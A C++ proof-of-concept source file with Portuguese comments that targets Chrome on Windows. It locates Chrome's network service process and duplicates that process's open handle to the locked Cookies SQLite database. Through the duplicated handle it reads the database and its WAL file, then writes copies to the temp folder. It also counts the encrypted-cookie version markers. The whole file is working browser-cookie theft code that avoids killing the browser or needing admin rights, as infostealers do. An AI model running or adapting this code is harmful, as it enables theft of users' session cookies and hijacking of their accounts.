// language: C++, file: abe_dup_probe.cpp, target: Windows 11, MinGW g++ 16
// Prova da primitiva de leitura de arquivo travado: acha o processo do servico
// de rede do chrome, enumera os handles de arquivo dele, duplica o handle do
// Cookies com NtDuplicateObject e le o SQLite pelo handle duplicado.
// Nao mata o navegador, nao pede admin.
#include <windows.h>
#include <tlhelp32.h>
#include <winternl.h>

#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <string>
#include <vector>

namespace {

constexpr ULONG kSystemExtendedHandleInformation = 64;
constexpr ULONG kProcessCommandLineInformation = 60;
constexpr NTSTATUS kInfoLengthMismatch = static_cast<NTSTATUS>(0xC0000004L);

struct HandleEntryEx {
    void* Object;
    ULONG_PTR UniqueProcessId;
    HANDLE HandleValue;
    ULONG GrantedAccess;
    USHORT CreatorBackTraceIndex;
    USHORT ObjectTypeIndex;
    ULONG HandleAttributes;
    ULONG Reserved;
};

struct HandleInfoEx {
    ULONG_PTR NumberOfHandles;
    ULONG_PTR Reserved;
    HandleEntryEx Handles[1];
};

using NtQuerySystemInformationFn = NTSTATUS(NTAPI*)(ULONG, void*, ULONG, ULONG*);
using NtDuplicateObjectFn = NTSTATUS(NTAPI*)(HANDLE, HANDLE, HANDLE, PHANDLE,
                                             ACCESS_MASK, ULONG, ULONG);
using NtQueryObjectFn = NTSTATUS(NTAPI*)(HANDLE, ULONG, void*, ULONG, ULONG*);
using NtQueryInformationProcessFn = NTSTATUS(NTAPI*)(HANDLE, ULONG, void*, ULONG,
                                                     ULONG*);

struct Ntdll {
    NtQuerySystemInformationFn query = nullptr;
    NtDuplicateObjectFn duplicate = nullptr;
    NtQueryObjectFn query_object = nullptr;
    NtQueryInformationProcessFn query_process = nullptr;
};

Ntdll load_ntdll() {
    Ntdll api{};
    HMODULE module = GetModuleHandleW(L"ntdll.dll");
    if (!module) module = LoadLibraryW(L"ntdll.dll");
    if (!module) return api;
    api.query = reinterpret_cast<NtQuerySystemInformationFn>(
        GetProcAddress(module, "NtQuerySystemInformation"));
    api.duplicate = reinterpret_cast<NtDuplicateObjectFn>(
        GetProcAddress(module, "NtDuplicateObject"));
    api.query_object = reinterpret_cast<NtQueryObjectFn>(
        GetProcAddress(module, "NtQueryObject"));
    api.query_process = reinterpret_cast<NtQueryInformationProcessFn>(
        GetProcAddress(module, "NtQueryInformationProcess"));
    return api;
}

std::vector<DWORD> chrome_pids() {
    std::vector<DWORD> pids;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return pids;
    PROCESSENTRY32W entry{};
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snap, &entry)) {
        do {
            if (_wcsicmp(entry.szExeFile, L"chrome.exe") == 0) pids.push_back(entry.th32ProcessID);
        } while (Process32NextW(snap, &entry));
    }
    CloseHandle(snap);
    return pids;
}

std::wstring command_line(const Ntdll& api, DWORD pid) {
    if (!api.query_process) return {};
    HANDLE proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!proc) return {};
    std::vector<unsigned char> buffer(4096);
    ULONG needed = 0;
    NTSTATUS status = api.query_process(proc, kProcessCommandLineInformation,
                                        buffer.data(),
                                        static_cast<ULONG>(buffer.size()), &needed);
    if (status == kInfoLengthMismatch && needed > 0) {
        buffer.resize(needed + 64);
        status = api.query_process(proc, kProcessCommandLineInformation,
                                   buffer.data(),
                                   static_cast<ULONG>(buffer.size()), &needed);
    }
    CloseHandle(proc);
    if (status < 0) return {};
    const auto* text = reinterpret_cast<const UNICODE_STRING*>(buffer.data());
    if (!text->Buffer || text->Length == 0) return {};
    return std::wstring(text->Buffer, text->Length / sizeof(wchar_t));
}

bool enable_debug() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token))
        return false;
    LUID luid{};
    TOKEN_PRIVILEGES tp{};
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, L"SeDebugPrivilege", &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr) != 0;
    }
    CloseHandle(token);
    return ok;
}

std::wstring object_type_name(const Ntdll& api, HANDLE handle) {
    std::vector<unsigned char> buffer(2048);
    ULONG needed = 0;
    NTSTATUS status = api.query_object(handle, 2 /*ObjectTypeInformation*/,
                                       buffer.data(),
                                       static_cast<ULONG>(buffer.size()), &needed);
    if (status == kInfoLengthMismatch && needed > 0) {
        buffer.resize(needed + 64);
        status = api.query_object(handle, 2, buffer.data(),
                                  static_cast<ULONG>(buffer.size()), &needed);
    }
    if (status < 0) return {};
    const auto* type = reinterpret_cast<const UNICODE_STRING*>(buffer.data());
    if (!type->Buffer || type->Length == 0) return {};
    return std::wstring(type->Buffer, type->Length / sizeof(wchar_t));
}

std::wstring handle_name(HANDLE handle) {
    wchar_t path[32768] = {};
    DWORD n = GetFinalPathNameByHandleW(handle, path,
                                        static_cast<DWORD>(std::size(path)),
                                        FILE_NAME_NORMALIZED);
    if (n == 0 || n >= std::size(path)) return {};
    return std::wstring(path, n);
}

bool ends_with(const std::wstring& text, const std::wstring& suffix) {
    if (text.size() < suffix.size()) return false;
    return _wcsicmp(text.c_str() + (text.size() - suffix.size()), suffix.c_str()) == 0;
}

bool contains(const std::wstring& text, const wchar_t* needle) {
    return text.find(needle) != std::wstring::npos;
}

std::vector<unsigned char> read_handle(HANDLE handle, size_t cap) {
    std::vector<unsigned char> data;
    LARGE_INTEGER zero{};
    if (!SetFilePointerEx(handle, zero, nullptr, FILE_BEGIN)) return data;
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(handle, &size) || size.QuadPart <= 0) return data;
    size_t take = size.QuadPart > static_cast<LONGLONG>(cap)
                      ? cap
                      : static_cast<size_t>(size.QuadPart);
    data.resize(take);
    size_t done = 0;
    while (done < take) {
        DWORD chunk = static_cast<DWORD>(std::min<size_t>(take - done, 1u << 20));
        DWORD read = 0;
        if (!ReadFile(handle, data.data() + done, chunk, &read, nullptr) || read == 0) break;
        done += read;
    }
    data.resize(done);
    return data;
}

bool save(const wchar_t* path, const std::vector<unsigned char>& data) {
    HANDLE out = CreateFileW(path, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                             FILE_ATTRIBUTE_NORMAL, nullptr);
    if (out == INVALID_HANDLE_VALUE) return false;
    DWORD written = 0;
    bool ok = WriteFile(out, data.data(), static_cast<DWORD>(data.size()), &written, nullptr) != 0;
    CloseHandle(out);
    return ok;
}

}  // namespace

int main() {
    setvbuf(stdout, nullptr, _IONBF, 0);
    enable_debug();
    Ntdll api = load_ntdll();
    if (!api.query || !api.duplicate || !api.query_object || !api.query_process) {
        std::printf("{\"ok\":false,\"erro\":\"ntdll\"}\n");
        return 1;
    }

    std::vector<DWORD> pids;
    for (DWORD pid : chrome_pids()) {
        std::wstring cmd = command_line(api, pid);
        if (contains(cmd, L"network.mojom.NetworkService") ||
            contains(cmd, L"--utility-sub-type=network")) {
            pids.push_back(pid);
        }
    }
    if (pids.empty()) {
        std::printf("{\"ok\":false,\"erro\":\"network service nao encontrado\"}\n");
        return 2;
    }

    wchar_t temp_file[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, temp_file);
    wcscat_s(temp_file, L"2p_type_probe.bin");
    HANDLE own = CreateFileW(temp_file, GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                             CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY, nullptr);

    std::vector<unsigned char> buffer(1 << 20);
    ULONG needed = 0;
    NTSTATUS status = kInfoLengthMismatch;
    for (int tentativa = 0; tentativa < 10; ++tentativa) {
        status = api.query(kSystemExtendedHandleInformation, buffer.data(),
                           static_cast<ULONG>(buffer.size()), &needed);
        if (status != kInfoLengthMismatch) break;
        buffer.resize(buffer.size() * 2 + 4096);
    }
    if (status < 0) {
        std::printf("{\"ok\":false,\"erro\":\"query handles 0x%08lx\"}\n",
                    static_cast<unsigned long>(status));
        return 3;
    }
    const auto* info = reinterpret_cast<const HandleInfoEx*>(buffer.data());
    const ULONG_PTR total = info->NumberOfHandles;

    USHORT file_type_index = 0;
    std::wstring tipo_arquivo;
    if (own != INVALID_HANDLE_VALUE) {
        tipo_arquivo = object_type_name(api, own);
        for (ULONG_PTR i = 0; i < total; ++i) {
            if (info->Handles[i].UniqueProcessId == GetCurrentProcessId() &&
                info->Handles[i].HandleValue == own) {
                file_type_index = info->Handles[i].ObjectTypeIndex;
                break;
            }
        }
        CloseHandle(own);
        DeleteFileW(temp_file);
    }
    std::printf("{\"handles\":%llu,\"network_pids\":%zu,\"file_type_index\":%u,"
                "\"file_type\":\"%ls\"}\n",
                static_cast<unsigned long long>(total), pids.size(), file_type_index,
                tipo_arquivo.c_str());

    std::vector<unsigned char> cookies;
    std::vector<unsigned char> cookies_wal;
    int duplicados = 0;
    int nomes = 0;
    int achados = 0;
    ULONGLONG inicio = GetTickCount64();

    for (DWORD pid : pids) {
        HANDLE proc = OpenProcess(PROCESS_DUP_HANDLE | PROCESS_QUERY_LIMITED_INFORMATION,
                                  FALSE, pid);
        if (!proc) {
            std::printf("  pid %lu: OpenProcess falhou (%lu)\n", pid, GetLastError());
            continue;
        }
        std::printf("  pid %lu: varrendo\n", pid);
        for (ULONG_PTR i = 0; i < total && achados < 2; ++i) {
            if (GetTickCount64() - inicio > 25000) break;
            const HandleEntryEx& entry = info->Handles[i];
            if (entry.UniqueProcessId != pid) continue;
            if (file_type_index && entry.ObjectTypeIndex != file_type_index) continue;
            HANDLE duplicado = nullptr;
            NTSTATUS st = api.duplicate(proc, entry.HandleValue, GetCurrentProcess(),
                                        &duplicado, 0, 0, DUPLICATE_SAME_ACCESS);
            if (st < 0 || !duplicado) continue;
            ++duplicados;
            if (GetFileType(duplicado) != FILE_TYPE_DISK) {
                CloseHandle(duplicado);
                continue;
            }
            std::wstring nome = handle_name(duplicado);
            if (!nome.empty()) ++nomes;
            if (!nome.empty() && ends_with(nome, L"\\Network\\Cookies")) {
                cookies = read_handle(duplicado, 64u * 1024u * 1024u);
                ++achados;
                std::printf("  achado pid=%lu bytes=%zu\n", pid, cookies.size());
            }
            if (!nome.empty() && ends_with(nome, L"\\Network\\Cookies-wal")) {
                cookies_wal = read_handle(duplicado, 64u * 1024u * 1024u);
                std::printf("  wal pid=%lu bytes=%zu\n", pid, cookies_wal.size());
            }
            CloseHandle(duplicado);
        }
        CloseHandle(proc);
        if (achados >= 1) break;
    }

    if (cookies.empty()) {
        std::printf("{\"ok\":false,\"erro\":\"cookies nao encontrado\",\"duplicados\":%d,"
                    "\"nomes\":%d}\n", duplicados, nomes);
        return 4;
    }

    size_t v20 = 0;
    size_t v10 = 0;
    for (size_t i = 0; i + 3 < cookies.size(); ++i) {
        if (cookies[i] == 'v' && cookies[i + 1] == '2' && cookies[i + 2] == '0') ++v20;
        if (cookies[i] == 'v' && cookies[i + 1] == '1' && cookies[i + 2] == '0') ++v10;
    }

    wchar_t saida[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, saida);
    wcscat_s(saida, L"2p_cookies_snapshot.db");
    save(saida, cookies);
    if (!cookies_wal.empty()) {
        wchar_t wal[MAX_PATH] = {};
        GetTempPathW(MAX_PATH, wal);
        wcscat_s(wal, L"2p_cookies_snapshot.db-wal");
        save(wal, cookies_wal);
    }

    std::printf("{\"ok\":true,\"arquivo\":\"%ls\",\"bytes\":%zu,\"v20\":%zu,\"v10\":%zu,"
                "\"wal\":%zu,\"duplicados\":%d,\"nomes\":%d,\"ms\":%llu}\n",
                saida, cookies.size(), v20, v10, cookies_wal.size(), duplicados, nomes,
                static_cast<unsigned long long>(GetTickCount64() - inicio));
    return 0;
}
